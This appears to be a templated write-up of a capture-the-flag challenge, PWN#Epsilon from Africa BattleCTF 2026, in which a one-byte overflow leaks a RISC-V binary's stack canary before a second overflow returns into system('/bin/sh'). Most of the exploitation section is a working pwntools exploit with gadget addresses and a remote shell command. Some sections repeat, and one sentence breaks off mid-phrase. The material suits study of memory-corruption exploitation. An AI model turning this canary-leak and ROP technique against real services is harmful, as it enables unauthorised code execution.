# PWN#Epsilon — RISC-V vault: one-byte canary leak to system("/bin/sh")

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8F03AFC2FD585EDB`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWNEPSILON.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNEPSILON.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#Epsilon — 64 points. Get a shell on the remote host and read the flag. The handout is a single vault binary: It is non-PIE, NX is enabled, and it does have a stack canary — checksec misses it because the binary is static and stripped.

## Concept

PWN#Epsilon — 64 points. Get a shell on the remote host and read the flag. The handout is a single vault binary: It is non-PIE, NX is enabled, and it does have a stack canary — checksec misses it because the binary is static and stripped.

## Objective

Reproduce the documented solution for PWN#Epsilon — RISC-V vault: one-byte canary leak to system("/bin/sh") and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The vulnerable function
- The vulnerable function (command 2)
- Exploit
- Local reproduction

## Tools

netcat, python, pwntools, checksec

## Phases

### analysis: The vulnerable function

main at 0x10608 uses a 96-byte frame with a 64-byte name buffer. It performs two reads: The first read writes 65 bytes. The 65th byte overwrites the least-significant byte of the stack canary (normally 0x00). Because printf("%s") continues until a NUL byte, the output after the name includes: the 65 input bytes, the remaining 7 bytes of the canary, the saved s0 and whatever follows until the next NUL. That is enough to reconstruct the canary: The second read then gives a classic stack overflow a

```c
read(0, buf, 65);            // one byte past the 64-byte buffer
printf("Hello, %s\n", buf);  // string leak
read(0, buf, 200);           // full overflow
```

**Expected:** output after the name includes: the 65 input bytes, the remaining 7 bytes of the canary, the saved s0 and whatever follows until the next NUL.

### analysis: The vulnerable function (command 2)

main at 0x10608 uses a 96-byte frame with a 64-byte name buffer. It performs two reads: The first read writes 65 bytes. The 65th byte overwrites the least-significant byte of the stack canary (normally 0x00). Because printf("%s") continues until a NUL byte, the output after the name includes: the 65 input bytes, the remaining 7 bytes of the canary, the saved s0 and whatever follows until the next NUL. That is enough to reconstruct the canary: The second read then gives a classic stack overflow a

```python
canary = u64(b"\x00" + leak[65:72])
```

**Expected:** output after the name includes: the 65 input bytes, the remaining 7 bytes of the canary, the saved s0 and whatever follows until the next NUL.

### exploitation: Exploit

The remote shell runs as nobody; the flag is at /flag/flag.txt.

```python
#!/usr/bin/env python3
from pwn import *

context.arch = "riscv64"

CANARY_OFF   = 64
GADGET_MV_A0 = 0x156b8
DO_SYSTEM    = 0x10f6a
BIN_SH       = 0x52ab8

p = remote("{target_ip}", 5003)

p.recvuntil(b"Enter your name: ")
p.send(b"A" * 64 + b"B")

prompt = b"Leave a message for the vault keeper: "
data = p.recvuntil(prompt)
idx = data.find(b"Hello, ")
leak = data[idx + len(b"Hello, "):-len(prompt)]
if leak.endswith(b"\n"):
    leak = leak[:-1]

canary = u64(b"\x00" + leak[65:72])
log.success("canary = %#x" % canary)

payload  = b"A" * 64
payload += p64(canary)
payload += p64(BIN_SH)        # saved s0 -> a0 via the gadget
payload += p64(GADGET_MV_A0)  # saved ra
payload += p64(0)             # sp+0
payload += p64(0)             # sp+8
payload += p64(0)             # sp+16 (s0 reload)
payload += p64(DO_SYSTEM)     # sp+24 -> ra for the gadget
assert len(payload) == 120

p.send(payload)
p.recv(timeout=2)
p.sendline(b"cat /flag/flag.txt")
print(p.recv(timeout=4).decode(errors="replace"))
```

**Expected:** $ cat /flag/flag.txt
<REDACTED_FLAG>

### analysis: Local reproduction

The exploit was tested locally with qemu-riscv64 and a small busybox-static rootfs before being sent to the remote: The canary leak and control-flow chain behave identically under QEMU.

```bash
qemu-riscv64 -L tools/fakeroot ./vault
```

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWNEPSILON.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNEPSILON.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
